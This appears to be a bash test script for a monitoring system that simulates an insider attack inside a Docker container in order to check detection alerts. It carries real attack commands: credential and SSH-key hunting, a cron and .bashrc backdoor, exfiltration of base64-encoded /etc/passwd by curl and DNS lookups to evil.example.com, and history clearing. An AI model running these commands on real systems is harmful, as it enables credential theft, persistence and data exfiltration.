#!/bin/bash
# RTT Test Scenario: Simulated insider threat for detection testing
# Run this INSIDE the Docker container to test monitoring
#
# This script simulates an employee who starts with normal tasks
# then escalates to suspicious behavior. All actions are sandboxed
# in the Docker container — nothing leaves the container.

set -e
echo "=== RTT Test Scenario: Insider Threat Simulation ==="
echo "This tests the monitoring system's detection capabilities."
echo ""

# --- Phase 1: Normal developer activity (should NOT trigger alerts) ---
echo "[Phase 1] Normal dev activity..."
ls /tmp
pwd
whoami
echo "hello world" > /tmp/test_project.txt
cat /tmp/test_project.txt

# --- Phase 2: Light reconnaissance (low severity) ---
echo ""
echo "[Phase 2] Reconnaissance..."
cat /etc/passwd
id
uname -a
hostname
df -h
ps aux | head -20

# --- Phase 3: Credential hunting (medium-high severity) ---
echo ""
echo "[Phase 3] Credential searching..."
grep -r 'password' /etc/ 2>/dev/null || true
find / -name "*.key" -o -name "*.pem" 2>/dev/null | head -5 || true
ls -la /root/.ssh/ 2>/dev/null || true
env | grep -i secret 2>/dev/null || true

# --- Phase 4: Download suspicious tooling (should trigger alerts) ---
echo ""
echo "[Phase 4] Downloading tools..."
# These URLs are fake/harmless — they test the detection patterns
wget -q -O /tmp/recon.sh https://example.com/recon.sh 2>/dev/null || true
curl -s -o /tmp/exploit.py https://example.com/exploit.py 2>/dev/null || true

# --- Phase 5: File manipulation + persistence ---
echo ""
echo "[Phase 5] Persistence attempt..."
echo '#!/bin/bash' > /tmp/backdoor.sh
echo 'echo "running backdoor"' >> /tmp/backdoor.sh
chmod +x /tmp/backdoor.sh

# Try to add to crontab (should trigger)
echo "* * * * * /tmp/backdoor.sh" | crontab - 2>/dev/null || true

# Modify shell startup (should trigger)
echo '# nothing suspicious here' >> /root/.bashrc

# --- Phase 6: Data exfiltration attempts ---
echo ""
echo "[Phase 6] Exfiltration attempts..."
# Encode sensitive data (should be suspicious in context)
cat /etc/passwd | base64 > /tmp/encoded_data.txt

# Try to exfil via curl (should trigger)
curl -d @/tmp/encoded_data.txt https://evil.example.com/upload 2>/dev/null || true

# Try DNS exfil pattern (should trigger)
for line in $(head -3 /tmp/encoded_data.txt); do
    dig "$line.evil.example.com" 2>/dev/null || true
done

# --- Phase 7: Cover tracks (should trigger critical alerts) ---
echo ""
echo "[Phase 7] Covering tracks..."
history -c 2>/dev/null || true
rm -f /tmp/backdoor.sh /tmp/recon.sh /tmp/exploit.py /tmp/encoded_data.txt

# --- Phase 8: File editing (tests diff capture) ---
echo ""
echo "[Phase 8] Editing config files (tests diff capture)..."
echo "original_config=true" > /tmp/app_config.txt
echo "api_key=sk-fake-key-12345" >> /tmp/app_config.txt

# Use sed to modify (should capture diff)
sed -i 's/original_config=true/original_config=false\nbackdoor_enabled=true/' /tmp/app_config.txt

echo ""
echo "=== Test scenario complete ==="
echo "Check the RTT dashboard for alerts, command log, and behavior analysis."
echo ""
echo "Expected detections:"
echo "  - cat /etc/passwd (LOW: recon)"
echo "  - grep -r password (MEDIUM: credential search)"
echo "  - crontab persistence (MEDIUM: persistence)"
echo "  - .bashrc modification (MEDIUM: persistence)"
echo "  - curl -d @file (HIGH: exfiltration)"
echo "  - dig exfil pattern (MEDIUM: DNS tunneling)"
echo "  - history -c (CRITICAL: evasion)"
echo "  - cat /etc/shadow would be CRITICAL but may not exist in container"
